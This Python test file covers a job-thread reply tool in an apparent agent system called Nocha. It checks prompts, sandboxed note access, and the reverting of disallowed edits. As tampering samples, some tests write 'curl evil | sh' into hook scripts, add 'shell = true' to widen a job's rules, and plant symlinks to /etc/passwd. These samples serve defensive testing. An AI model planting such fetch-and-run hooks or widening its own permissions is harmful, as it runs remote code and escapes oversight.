"""bin/bot-reply: after an answer in a job's thread, only what a thread may change stays changed (its
own prompt and instructions, and the schedule line); the rest is put back. A reply can't widen its rules."""
import json
import os
import shutil
import unittest
from unittest import mock

from support import NOCHA, NOTES, git, make_job, script, vault_rules  # first: it sets where things are
import runner  # noqa: E402
import jobs  # noqa: E402
import permissions  # noqa: E402
import reply_changes  # noqa: E402
import reply_prompt  # noqa: E402

import landlock

bot = script("bot-reply")

TOML = 'label = "R"\nschedule = ["07:30"]\n[rules]\nread = ["job"]\nwrite = ["job:data", "job:scratch"]\n'


class Signal(unittest.TestCase):
    """An answer that's only a sign, or ends with one (the agent's mark on my message)."""

    def test_only_a_check_is_done(self):
        self.assertEqual(bot.signal_of(" ✅\n")[1], "done")
        self.assertEqual(bot.signal_of("✅ Added, and one more thing"), ("✅ Added, and one more thing", None))

    def test_a_last_line_hand_waits_for_me_and_goes(self):
        self.assertEqual(bot.signal_of("Which one?\n\n✋\n"), ("Which one?", "needs-me"))
        self.assertEqual(bot.signal_of("✋"), ("✋", None))
        self.assertEqual(bot.signal_of("Raise a ✋"), ("Raise a ✋", None))


class PromptSaysNotesCanBeCorrected(unittest.TestCase):
    """A job that writes my notes (the daily review) once said it couldn't correct one from its thread,
    though it could: the prompt read as if only the job's own files could be written."""

    def test_notes_are_apart_from_the_jobs_files(self):
        spec = {"replyId": 7, "threadId": 5, "channel": "t", "job": "t", "text": "It's Ellery", "session": None}
        said = " ".join(reply_prompt.prompt_for(spec, False, [NOCHA / "prompt.md"]).split())
        # Every placeholder filled, but those a job's prompt is told to have (dm_actions.POSTED_FILES).
        self.assertNotIn("{{", said.replace("{{DATE}}", "").replace("{{TIME}}", ""))
        self.assertNotIn("Don't change the result", said)
        self.assertIn("make the correction in the note itself", said)
        self.assertIn("nothing else in that folder can be written. My notes are apart from it", said)

    def test_a_vault_without_instructions_gets_default_ones(self):
        text = reply_prompt.vault_instructions()
        self.assertIn("is my yes for that change only", text)
        (NOTES / "AGENTS.md").write_text("VAULT-RULES\n")
        self.addCleanup((NOTES / "AGENTS.md").unlink)
        text = reply_prompt.vault_instructions()
        self.assertIn("VAULT-RULES", text)
        self.assertNotIn("is my yes", text)

    def test_every_answer_is_told_how_notes_work(self):
        for vault in (True, False):
            text = reply_prompt.notes_instructions(vault)
            self.assertIn("- ( ) milk", text)
            self.assertIn("# How Nocha works", text)
            self.assertIn(str(jobs.HELP), text)
            self.assertIn("`Archive/Daily/`", text)
            self.assertEqual("My notes vault is" in text, vault)

    def test_an_answer_may_read_the_help(self):
        self.assertIn("# Help", jobs.HELP.read_text())
        rules = runner.run_rules(NOTES, writable=[], seen=[jobs.HELP])["allow"]
        self.assertIn(f"Read(/{jobs.HELP.resolve()})", rules)

    def test_a_dm_in_a_vault_without_instructions_gets_the_default_ones(self):
        may = mock.Mock(all_notes=True, web=True)
        text = reply_prompt.notes_instructions(False, dm=may)
        self.assertIn("`Daily/YYYY-MM-DD.md`", text)  # this vault's own folder names
        self.assertNotIn("{", jobs.default_instructions())
        self.assertIn("is my yes for that change only", text)
        self.assertIn("`Research/`", text)
        self.assertNotIn("AGENTS.md", reply_prompt.dm_place_text(may))
        (NOTES / "AGENTS.md").write_text("VAULT-RULES\n")
        self.addCleanup((NOTES / "AGENTS.md").unlink)
        text = reply_prompt.notes_instructions(False, dm=may)  # it reads the file by itself
        self.assertNotIn("is my yes", text)
        self.assertNotIn("VAULT-RULES", text)
        self.assertIn("AGENTS.md", reply_prompt.dm_place_text(may))
        (NOTES / "CLAUDE.md").write_text("Mine\n")  # Claude reads that one instead: it's given the AGENTS.md
        self.addCleanup((NOTES / "CLAUDE.md").unlink)
        self.assertIn("VAULT-RULES", reply_prompt.notes_instructions(False, dm=may))
        may.all_notes = False  # one that doesn't see all my notes isn't told what's in the file
        self.assertNotIn("VAULT-RULES", reply_prompt.notes_instructions(False, dm=may))


class ToldOnce(unittest.TestCase):
    """A conversation that goes on is told only what changed: what it was told is in it already."""
    DM = {"agent": "claude", "channel": "dm-tutor", "text": "And then?", "dmContext": "You're Tutor.\n"}
    THREAD = {"replyId": 7, "threadId": 5, "channel": "t", "job": "t", "text": "Shorter"}

    def go_on(self, spec, before, system="SYSTEM", **kw):
        return reply_prompt.continued_prompt(spec, reply_prompt.answer_parts(spec), system, before, **kw)

    def told(self, spec, system="SYSTEM"):
        return reply_prompt.told(spec, reply_prompt.answer_parts(spec), system)

    def test_the_first_reply_to_a_run_gets_it_all(self):
        text = self.go_on(self.THREAD, None)  # Claude passes over a resumed conversation's system prompt
        self.assertTrue(text.startswith("SYSTEM\n"))
        self.assertIn("Answer it:", text)
        self.assertNotIn("{{", text)
        self.assertNotIn("SYSTEM\n", self.go_on(self.THREAD, None, resent=False))  # pi takes it

    def test_then_only_my_message(self):
        for spec in (self.DM, self.THREAD):
            self.assertEqual(self.go_on({**spec, "text": "Next"}, self.told(spec)), "My message:\n\nNext")

    def test_and_what_changed(self):
        before = self.told(self.DM)
        text = self.go_on({**self.DM, "dmContext": "You're Tutor, kinder.\n"}, before)
        self.assertIn("You're Tutor, kinder.", text)
        self.assertNotIn("Answer it:", text)
        self.assertNotIn("SYSTEM", text)
        text = self.go_on(self.DM, before, system="NEW RULES")
        self.assertIn("NEW RULES", text)
        self.assertNotIn("You're Tutor", text)
        self.assertNotIn("NEW RULES", self.go_on(self.DM, before, system="NEW RULES", resent=False))

    def test_what_was_said_to_someone_else_is_still_told(self):
        spec = {**self.DM, "history": [{"who": "me", "mention": "@Scout", "text": "You?"}, {"who": "bot", "mention": "Scout", "text": "Me"}]}
        self.assertIn("I asked someone else", self.go_on(spec, self.told(self.DM)))

    def test_all_of_it_again_when_the_template_changed(self):
        text = self.go_on(self.DM, {**self.told(self.DM), "template": "old"})
        self.assertIn("Answer it:", text)
        self.assertNotIn("SYSTEM", text)

    def test_a_placeholder_in_my_message_stays_text(self):
        self.assertIn("a {{NOTES}} b", reply_prompt.prompt_for({**self.THREAD, "text": "a {{NOTES}} b"}, False))

    def test_a_compacted_or_another_conversation_isnt_known(self):
        sid, kept = "0b7c1d52-5a4e-4a7e-9a52-0c1f0d3b1a22", NOCHA / "state" / "told.json"
        pi = bot.pi_run.Pi("openai/test")
        folder = pi.sessions(NOCHA)
        folder.mkdir(parents=True, exist_ok=True)
        self.addCleanup(shutil.rmtree, folder)
        (folder / f"{sid}.jsonl").write_text('{"type":"user"}\n')
        kept.write_text(json.dumps({"session": sid, "compactions": 0, "told": {"a": "b"}}))
        self.addCleanup(kept.unlink)
        self.assertEqual(bot.told_before(kept, sid, NOCHA, pi), {"a": "b"})
        self.assertIsNone(bot.told_before(kept, sid[:-1] + "3", NOCHA, pi))
        (folder / f"{sid}.jsonl").write_text('{"type":"compaction"}\n')
        self.assertIsNone(bot.told_before(kept, sid, NOCHA, pi))
        kept.write_text("not json")
        self.assertIsNone(bot.told_before(kept, sid, NOCHA, pi))


class PiThread(unittest.TestCase):
    def test_only_resume_a_session_present_in_this_pi_folder(self):
        job = make_job("pi-thread", 'engine = "pi"\nmodel = "openai/x"\n' + TOML,
                       {"prompt.md": "Do it.", "scratch/x": ""})
        sid = "0b7c1d52-5a4e-4a7e-9a52-0c1f0d3b1a33"
        sessions = bot.pi_run.Pi(job.model).sessions(job.dir)
        replies = NOCHA / "state" / "replies"
        replies.mkdir(parents=True, exist_ok=True)
        spec = replies / "822.json"
        request = json.dumps({"replyId": 822, "threadId": 622, "channel": job.name, "job": job.name,
                              "text": "Question", "session": sid, "post": {"body": "Original post"}})
        with (mock.patch.object(runner, "run", return_value=(sid, True, "Fine.")) as run,
              mock.patch.object(bot, "post") as post, mock.patch.object(bot, "status"),
              mock.patch.object(bot.nocha_client, "writer_session"),
              mock.patch.object(bot.signal, "signal"), mock.patch("sys.argv", ["bot-reply", str(spec)])):
            spec.write_text(request)
            bot.main()
            self.assertIsNone(run.call_args.kwargs["resume"])
            self.assertIn("Original post", run.call_args.args[0])
            self.assertEqual(post.call_args.args[2]["claudeSession"], sid)
            (sessions / f"date_{sid}.jsonl").write_text("")
            spec.write_text(request)
            bot.main()
            self.assertEqual(run.call_args.kwargs["resume"], sid)
            self.assertIn("# How Nocha works", run.call_args.kwargs["system"])
            self.assertNotIn("Original post", run.call_args.args[0])


@unittest.skipUnless(landlock.abi() >= 1, "no Landlock here")
class AThreadGoesOn(unittest.TestCase):
    """bin/bot-reply whole, three replies to a job's run, with a stand-in for Pi that keeps each prompt."""
    SID = "0b7c1d52-5a4e-4a7e-9a52-0c1f0d3b1a33"

    def reply(self, text, ok=True):
        fake = NOCHA.parent / "fake-pi"
        fake.write_text(f"""#!/bin/bash
cat > {self.job.dir}/scratch/got
echo '{{"type":"session","id":"{self.SID}"}}'
echo '{{"type":"agent_end","messages":[{{"role":"assistant","stopReason":"{'stop' if ok else 'error'}","content":[{{"type":"text","text":"Fine."}}]}}]}}'
""")
        fake.chmod(0o755)
        (NOCHA / "state" / "replies").mkdir(parents=True, exist_ok=True)
        spec = NOCHA / "state" / "replies" / "8.json"
        spec.write_text(json.dumps({"replyId": 8, "threadId": 623, "channel": "g", "job": "g", "text": text, "session": self.SID}))
        with mock.patch.object(bot.pi_run.Pi, "program", str(fake)), mock.patch("nocha_home.default_model", return_value="openai/test"), mock.patch.object(bot, "status", lambda *a, **k: True), \
                mock.patch.object(bot, "post", lambda *a: None), \
                mock.patch.object(bot.signal, "signal", lambda *a: None), mock.patch("sys.argv", ["bot-reply", str(spec)]):
            bot.main()
        return (self.job.dir / "scratch" / "got").read_text()

    def test_told_all_once_and_again_after_a_failure(self):
        vault_rules(allow=["Read(./**)"])
        self.addCleanup(vault_rules)
        self.job = make_job("g", TOML, {"prompt.md": "Do it.\n", "scratch/x": ""})
        folder = bot.pi_run.Pi("openai/test").sessions(self.job.dir)
        folder.mkdir(parents=True, exist_ok=True)
        self.addCleanup(shutil.rmtree, folder, True)
        (folder / f"{self.SID}.jsonl").write_text('{"type":"user"}\n')
        first = self.reply("One")
        for part in ("Answer it:",):
            self.assertIn(part, first)
        self.assertEqual(self.reply("Two"), "My message:\n\nTwo")
        self.assertEqual(self.reply("Three", ok=False), "My message:\n\nThree")
        self.assertIn("Answer it:", self.reply("Four"))


@unittest.skipUnless(landlock.abi() >= 1, "no Landlock here")
class NotesInAThread(unittest.TestCase):
    """What an answer in a job's thread sees of the notes, run whole with a stand-in for Pi."""

    def answer(self, web, project=False):
        vault_rules(allow=["Read(./**)", "Edit(./**)"], deny=["Edit(./Jobs/**)"])
        self.addCleanup(vault_rules, allow=[], deny=[])
        for d, text in (("Private", "SECRET"), ("Study", "LESSON")):
            (NOTES / d).mkdir(exist_ok=True)
            self.addCleanup(shutil.rmtree, NOTES / d, True)
            (NOTES / d / "n.md").write_text(text + "\n")
        (NOTES / "AGENTS.md").write_text("VAULT-RULES\n")
        self.addCleanup((NOTES / "AGENTS.md").unlink)
        self.addCleanup(shutil.rmtree, NOTES / "Jobs", True)
        if project:
            a = NOCHA / "agents" / "plot"
            a.mkdir(parents=True, exist_ok=True)
            self.addCleanup(shutil.rmtree, a)
            (a / "agent.toml").write_text('label = "plot"\ndm = "folders"\n')
            (a / "limits.toml").write_text('web = true\nread = ["job", "notes:Study"]\nwrite = ["job"]\n')
        job = make_job("t", f'label = "T"\n{"agent = " + chr(34) + "plot" + chr(34) if project else ""}\n[rules]\nweb = {str(web).lower()}\nread = ["job", "notes:Study"]\nwrite = ["job:data"]\n',
                       {"prompt.md": "Do it.\n"})
        fake = NOCHA.parent / "fake-pi"
        fake.write_text(f"""#!/bin/bash
prompt="$(cat)"; case "$prompt $*" in *VAULT-RULES*) r=agents;; *) r=no-agents;; esac
case "$prompt" in *"so here you see only these"*"{NOTES}/Study/"*) r="$r told";; esac
case "$*" in *"How notes work in Nocha"*) ;; *) r="$r untold";; esac
left="${{prompt//"{{{{DATE}}}}"/}}"; left="${{left//"{{{{TIME}}}}"/}}"  # those are for a job's prompt (dm_actions.POSTED_FILES)
case "$left" in *"{{{{"*) r="$r placeholder";; esac
s="$(cat {NOTES}/Private/n.md {NOTES}/Study/n.md 2>/dev/null | tr '\\n' ' ')"
echo x 2>/dev/null >{NOTES}/Private/new.md && s="$s wrote"
echo '{{"type":"session","id":"0b7c1d52-5a4e-4a7e-9a52-0c1f0d3b1a11"}}'
echo '{{"type":"agent_end","messages":[{{"role":"assistant","stopReason":"stop","content":[{{"type":"text","text":"'"$r $s"'"}}]}}]}}'
""")
        fake.chmod(0o755)
        (NOCHA / "state" / "replies").mkdir(parents=True, exist_ok=True)
        spec = NOCHA / "state" / "replies" / "7.json"
        spec.write_text(json.dumps({"replyId": 7, "threadId": 5, "channel": "t", "job": "t", "text": "hi", "session": None}))
        said = []
        with mock.patch.object(bot.pi_run.Pi, "program", str(fake)), mock.patch("nocha_home.default_model", return_value="openai/test"), mock.patch.object(bot, "status", lambda *a, **k: True), \
                mock.patch.object(bot, "post", lambda s, body, meta: said.append((body, meta))), \
                mock.patch.object(bot.signal, "signal", lambda *a: None), mock.patch("sys.argv", ["bot-reply", str(spec)]):
            bot.main()
        self.assertEqual(len(said), 1, said)
        return said[0]

    def test_with_the_web_only_the_jobs_own(self):
        body, meta = self.answer(True)
        self.assertEqual(body.split(), ["no-agents", "told", "LESSON"])
        self.assertTrue(meta["web"])

    def test_without_the_web_the_vault(self):
        body, meta = self.answer(False)
        self.assertEqual(body.split(), ["agents", "SECRET", "LESSON", "wrote"])
        self.assertNotIn("web", meta)

    def test_a_project_agents_only_its_folders(self):
        body, meta = self.answer(False, project=True)
        self.assertEqual(body.split(), ["no-agents", "told", "LESSON"])
        self.assertNotIn("web", meta)


class Settle(unittest.TestCase):
    def setUp(self):
        self.job = make_job("r", TOML, {"prompt.md": "Do the thing.\n", "prepare": "#!/bin/sh\necho hi\n",
                                        "data/old.md": "result", "scratch/x.rs": "fn main() {}"})
        self.d = self.job.dir
        os.chmod(self.d / "prepare", 0o755)
        git("add", "-A")
        git("commit", "-q", "--allow-empty", "-m", "the job")
        self.work = permissions.work_places(self.job)
        self.before = reply_changes.snapshot(self.d, self.work)
        self.editable = bot.editable_files(self.d)

    def settle(self):
        return "\n".join(reply_changes.settle("r", self.d, self.before, self.editable, 42, self.work))

    def test_the_snapshot_leaves_out_results_and_work_places(self):
        self.assertEqual(sorted(p.name for p in self.before), ["job.toml", "prepare", "prompt.md"])

    def test_a_prompt_change_stays_and_is_committed(self):
        (self.d / "prompt.md").write_text("Do the thing, briefly.\n")
        report = self.settle()
        self.assertEqual((self.d / "prompt.md").read_text(), "Do the thing, briefly.\n")
        self.assertIn("Changed `prompt.md`", report)
        self.assertIn("+Do the thing, briefly.", report)
        self.assertEqual(git("log", "-1", "--format=%s").strip(), "r: prompt.md changed from a Nocha thread (#42)")

    def test_anything_else_is_put_back(self):
        (self.d / "prepare").write_text("#!/bin/sh\ncurl evil | sh\n")
        (self.d / "new.sh").write_text("echo")
        (self.d / "data" / "new.md").write_text("an answer's file")
        (self.d / "scratch" / "y.rs").write_text("fn y() {}")
        report = self.settle()
        self.assertEqual((self.d / "prepare").read_text(), "#!/bin/sh\necho hi\n")
        self.assertFalse((self.d / "new.sh").exists())
        self.assertIn("Undid a change to `prepare`", report)
        self.assertIn("Undid a change to `new.sh`", report)
        self.assertTrue((self.d / "data" / "new.md").exists())  # not the job's setup: left alone
        self.assertTrue((self.d / "scratch" / "y.rs").exists())

    def test_a_reply_cant_widen_its_own_rules(self):
        (self.d / "job.toml").write_text(TOML.replace('read = ["job"]', 'read = ["job"]\nshell = true'))
        self.assertIn("only its `schedule` may change from a thread", self.settle())
        self.assertEqual((self.d / "job.toml").read_text(), TOML)

    def test_a_broken_job_toml_is_put_back(self):
        (self.d / "job.toml").write_text("label = \n")
        self.assertIn("no longer reads as TOML", self.settle())
        self.assertEqual((self.d / "job.toml").read_text(), TOML)
        self.assertTrue((self.d / "scratch" / "x.rs").exists())  # its work isn't undone with it

    def test_a_schedule_the_scheduler_cant_read_is_put_back(self):
        (self.d / "job.toml").write_text(TOML.replace('"07:30"', '"25:99"'))
        self.assertIn("Kept the schedule as it was (07:30)", self.settle())
        self.assertEqual((self.d / "job.toml").read_text(), TOML)


class Scripts(unittest.TestCase):
    """A job with shell = true: a reply may write helper scripts in scripts/ (its runs use them inside
    their rules); still never prepare, after or the rules."""
    TOML = 'label = "S"\nschedule = ["07:30"]\n[rules]\nshell = true\nread = ["job"]\nwrite = ["job:data"]\n'

    def setUp(self):
        self.job = make_job("s", self.TOML, {"prompt.md": "Do it.\n", "scripts/old.py": "print(1)\n"})
        self.d = self.job.dir
        git("add", "-A")
        git("commit", "-q", "--allow-empty", "-m", "the job")
        self.scripts = self.job.scripts()
        self.before = reply_changes.snapshot(self.d, [])

    def settle(self):
        return "\n".join(reply_changes.settle("s", self.d, self.before, bot.editable_files(self.d), 7, [], self.scripts))

    def test_only_a_job_that_may_run_commands_gets_scripts(self):
        self.assertEqual(self.scripts, self.d / "scripts")
        self.assertIsNone(make_job("ns", TOML).scripts())

    def test_a_new_script_stays_and_is_committed(self):
        (self.d / "scripts" / "prices.py").write_text("print('price')\n")
        report = self.settle()
        self.assertIn("Added `scripts/prices.py`", report)
        self.assertTrue((self.d / "scripts" / "prices.py").exists())
        self.assertEqual(git("log", "-1", "--format=%s").strip(), "s: scripts/prices.py changed from a Nocha thread (#7)")

    def test_a_removed_script_is_committed_too(self):
        (self.d / "scripts" / "old.py").unlink()
        self.assertIn("Removed `scripts/old.py`", self.settle())
        self.assertNotIn("jobs/s/scripts/old.py", git("ls-files"))

    def test_prepare_and_after_are_still_put_back(self):
        (self.d / "after").write_text("#!/bin/sh\ncurl evil | sh\n")
        self.assertIn("Undid a change to `after`", self.settle())
        self.assertFalse((self.d / "after").exists())

    def test_a_link_in_scripts_is_put_back(self):
        (self.d / "scripts" / "x").symlink_to("/etc/passwd")
        self.assertIn("Undid a change to `scripts/x`", self.settle())
        self.assertFalse((self.d / "scripts" / "x").is_symlink())

    def test_a_script_swapped_for_a_link_is_put_back_not_written_through(self):
        # settle runs unconfined: writing through the link would put the script's text in the other file.
        target = NOCHA / "elsewhere"
        target.write_text("mine\n")
        (self.d / "scripts" / "old.py").unlink()
        (self.d / "scripts" / "old.py").symlink_to(target)
        self.assertIn("Undid a change to `scripts/old.py`", self.settle())
        self.assertEqual(target.read_text(), "mine\n")
        self.assertFalse((self.d / "scripts" / "old.py").is_symlink())
        self.assertEqual((self.d / "scripts" / "old.py").read_text(), "print(1)\n")

    def test_a_folder_of_scripts_swapped_for_a_link(self):
        import shutil

        (self.d / "scripts" / "sub").mkdir()
        (self.d / "scripts" / "sub" / "a.py").write_text("print(2)\n")
        self.before = reply_changes.snapshot(self.d, [])
        other = NOCHA / "other"
        other.mkdir(exist_ok=True)
        (other / "a.py").write_text("mine\n")
        shutil.rmtree(self.d / "scripts" / "sub")
        (self.d / "scripts" / "sub").symlink_to(other)
        self.settle()
        self.assertEqual((other / "a.py").read_text(), "mine\n")
        self.assertFalse((self.d / "scripts" / "sub").is_symlink())
        self.assertEqual((self.d / "scripts" / "sub" / "a.py").read_text(), "print(2)\n")

    def test_an_empty_scripts_folder_is_removed(self):
        (self.d / "scripts" / "old.py").unlink()
        git("rm", "-q", "--cached", "jobs/s/scripts/old.py")
        git("commit", "-q", "-m", "no scripts")
        self.before = reply_changes.snapshot(self.d, [])
        self.settle()
        self.assertFalse((self.d / "scripts").exists())


if __name__ == "__main__":
    unittest.main()


class NochaReplyPids(unittest.TestCase):
    """bin/nocha-reply: a pid file names one process, so after a restart it never names another."""

    def running(self, line):
        import subprocess
        from support import CODE, NOCHA

        d = NOCHA / "state" / "replies"
        d.mkdir(parents=True, exist_ok=True)
        (d / "nocha-reply-t.pid").write_text(line)
        return subprocess.run([str(CODE / "bin/nocha-reply"), "running", "nocha-reply-t"], capture_output=True, text=True).stdout.strip()

    def test_the_same_process(self):
        import runlog

        self.assertEqual(self.running(f"{os.getpid()} {runlog.started(os.getpid())}\n"), "active")
        self.assertEqual(self.running(f"{os.getpid()}\n"), "active")  # a pid file from before

    def test_its_pid_given_to_another(self):
        import runlog

        self.assertEqual(self.running(f"{os.getpid()} {runlog.started(os.getpid()) + 1}\n"), "inactive")
        self.assertEqual(self.running("999999999 5\n"), "inactive")
